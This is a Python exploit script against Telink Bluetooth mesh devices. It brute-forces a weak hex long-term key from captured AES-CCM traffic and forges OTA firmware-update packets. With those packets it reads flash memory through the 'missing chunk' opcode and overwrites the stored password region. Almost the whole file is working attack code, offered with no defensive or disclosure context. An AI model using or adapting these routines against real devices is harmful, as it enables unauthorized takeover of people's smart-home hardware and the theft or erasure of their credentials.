import concurrent.futures
import struct
from Crypto.Cipher import AES

TELINK_VENDOR_ID = 0x0211
OPCODE_OTA_DATA = 0xC6
OPCODE_OTA_END = 0xC7
OPCODE_OTA_MISSING = 0xC8
CHUNK_SIZE = 13


def build_ccm_nonce(mac_bytes: bytes, sno: bytes) -> bytes:
    return b"\x00" + mac_bytes[:4] + b"\x01" + sno[:3] + b"\x00" * 7


def test_ltk_range(args):
    start, end, nonce, ciphertext, expected_mic = args
    for val in range(start, end):
        hex_str = f"{val:08x}".encode("ascii")
        ltk = b"\x00" * 8 + hex_str
        cipher = AES.new(ltk, AES.MODE_CCM, nonce=nonce, mac_len=4)
        try:
            plaintext = cipher.decrypt_and_verify(ciphertext, expected_mic)
            return ltk, plaintext
        except ValueError:
            continue
    return None


def crack_short_hex_ltk(nonce: bytes, ciphertext: bytes, mic: bytes, workers: int = 16):
    total = 16**8
    step = total // workers
    ranges = [(i * step, (i + 1) * step, nonce, ciphertext, mic) for i in range(workers)]
    with concurrent.futures.ProcessPoolExecutor(max_workers=workers) as pool:
        for res in pool.map(test_ltk_range, ranges):
            if res is not None:
                return res
    return None


def build_forged_ota_start() -> bytes:
    return struct.pack("<BH", OPCODE_OTA_DATA, TELINK_VENDOR_ID) + bytes([0x01, 0xFF, 0x00, 0xFF, 0x00, 0xFF, 0x04, 0x00])


def build_flash_read_recovery(target_addr: int = 0x77020) -> list[bytes]:
    idx0 = target_addr // CHUNK_SIZE
    idx1 = idx0 + 1
    return [
        struct.pack("<BHH", OPCODE_OTA_MISSING, TELINK_VENDOR_ID, idx0),
        struct.pack("<BHH", OPCODE_OTA_MISSING, TELINK_VENDOR_ID, idx1),
    ]


def build_nor_password_wipe(slave_ota_base: int = 0x40000, target_addr: int = 0x77020) -> list[bytes]:
    rel = target_addr - slave_ota_base
    idx0 = rel // CHUNK_SIZE
    idx1 = idx0 + 1
    chunk0 = b"\xff" * 9 + b"\x00" * 4
    chunk1 = b"\x00" * 12 + b"\xff"
    return [
        struct.pack("<BHH", OPCODE_OTA_DATA, TELINK_VENDOR_ID, idx0) + chunk0,
        struct.pack("<BHH", OPCODE_OTA_DATA, TELINK_VENDOR_ID, idx1) + chunk1,
    ]
